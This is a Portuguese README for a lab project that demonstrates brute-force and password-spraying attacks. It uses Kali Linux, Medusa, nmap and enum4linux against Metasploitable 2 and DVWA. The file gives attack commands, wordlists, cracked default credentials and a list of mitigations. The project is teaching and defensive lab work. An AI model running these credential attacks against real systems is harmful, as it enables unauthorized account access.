📌 Projeto: Ataque de Força Bruta com Kali Linux e Medusa
📖 Descrição do Projeto

Este projeto demonstra a simulação de ataques de força bruta em um ambiente controlado, utilizando o sistema Kali Linux e a ferramenta Medusa, aplicados contra serviços vulneráveis presentes na máquina Metasploitable 2 e na aplicação web Damn Vulnerable Web Application.

O objetivo é compreender como ataques de autenticação funcionam, identificar vulnerabilidades e aplicar boas práticas de mitigação.

⚠️ Todos os testes foram realizados exclusivamente em laboratório isolado para fins educacionais.

🎯 Objetivos de Aprendizagem
Compreender ataques de força bruta em serviços de rede
Utilizar ferramentas de pentest do Kali Linux
Explorar autenticação fraca em serviços FTP, SMB e aplicações web
Documentar testes de segurança
Utilizar GitHub como portfólio técnico
🖥️ Ambiente de Laboratório

O laboratório foi montado utilizando Oracle VM VirtualBox com duas máquinas virtuais.

Máquina	Sistema	Função
Kali Linux	Pentest	Máquina atacante
Metasploitable 2	Linux Vulnerável	Máquina alvo

Rede utilizada:

VirtualBox Host-Only Network

Exemplo de IPs:

Kali Linux:        192.168.56.101
Metasploitable 2:  192.168.56.102
🔎 Etapa 1 — Descoberta de Serviços

Antes do ataque, foi realizado um scan de portas usando Nmap.

nmap -sV 192.168.56.102

Resultado resumido:

21/tcp   open  ftp
22/tcp   open  ssh
80/tcp   open  http
139/tcp  open  netbios
445/tcp  open  smb

Esses serviços serão utilizados nos testes.

🔐 Etapa 2 — Ataque de Força Bruta em FTP

Serviço alvo:

FTP

Criamos duas wordlists simples.

users.txt
msfadmin
admin
user
test
pass.txt
123456
password
admin
msfadmin

Executando o ataque com Medusa:

medusa -h 192.168.56.102 -U users.txt -P pass.txt -M ftp

Resultado obtido:

ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin

Login validado:

ftp 192.168.56.102
login: msfadmin
password: msfadmin

Acesso concedido com sucesso.

🌐 Etapa 3 — Ataque em Login Web (DVWA)

Foi utilizado o DVWA instalado na máquina Metasploitable.

Acesso:

http://192.168.56.102/dvwa

Login padrão:

admin
password

Configuração do nível de segurança:

DVWA Security → Low

Simulação de ataque com lista de senhas:

medusa -h 192.168.56.102 -u admin -P pass.txt -M http

O objetivo foi demonstrar como formularios web sem proteção podem ser explorados por automação.

🖥️ Etapa 4 — Password Spraying em SMB

Primeiro enumeramos usuários com enum4linux.

enum4linux 192.168.56.102

Usuários encontrados:

root
msfadmin
user
service

Criamos lista:

smb_users.txt
root
msfadmin
user

Ataque com Medusa:

medusa -h 192.168.56.102 -U smb_users.txt -p password -M smbnt

Password spraying consiste em testar uma senha comum contra vários usuários.

Resultado:

ACCOUNT FOUND: msfadmin : password
📂 Estrutura do Repositório

Sugestão de estrutura no GitHub:

bruteforce-medusa-lab/
│
├── README.md
├── wordlists
│   ├── users.txt
│   ├── pass.txt
│   └── smb_users.txt
│
├── scripts
│   └── scan.sh
│
└── images
    ├── nmap_scan.png
    ├── medusa_ftp.png
    ├── medusa_smb.png
🛡️ Medidas de Mitigação

Após os testes, foram identificadas algumas vulnerabilidades comuns.

1️⃣ Políticas de senha forte

Evitar senhas simples como:

123456
password
admin

Implementar:

mínimo de 12 caracteres
caracteres especiais
letras maiúsculas e minúsculas
2️⃣ Bloqueio de tentativas de login

Configurar:

fail2ban
account lockout

Após múltiplas tentativas falhadas.

3️⃣ CAPTCHA em formulários

Aplicações web devem implementar:

CAPTCHA
Rate limiting
autenticação multifator
4️⃣ Monitoramento de logs

Ferramentas SIEM podem identificar ataques de força bruta.

Exemplo:

Wazuh
Elastic Stack
📚 Conclusão

Este laboratório permitiu compreender na prática:

Como ataques de força bruta funcionam
Como ferramentas automatizam tentativas de login
A importância de políticas de segurança adequadas

Ambientes vulneráveis como o Metasploitable 2 são essenciais para aprendizado em cybersecurity, pois permitem praticar técnicas ofensivas e defensivas sem risco a sistemas reais.

🔗 Referências
Documentação oficial do Kali Linux
Documentação do Medusa
Projeto Damn Vulnerable Web Application
Manual do Nmap
👨‍💻 Autor

Projeto desenvolvido para fins educacionais na plataforma DIO.
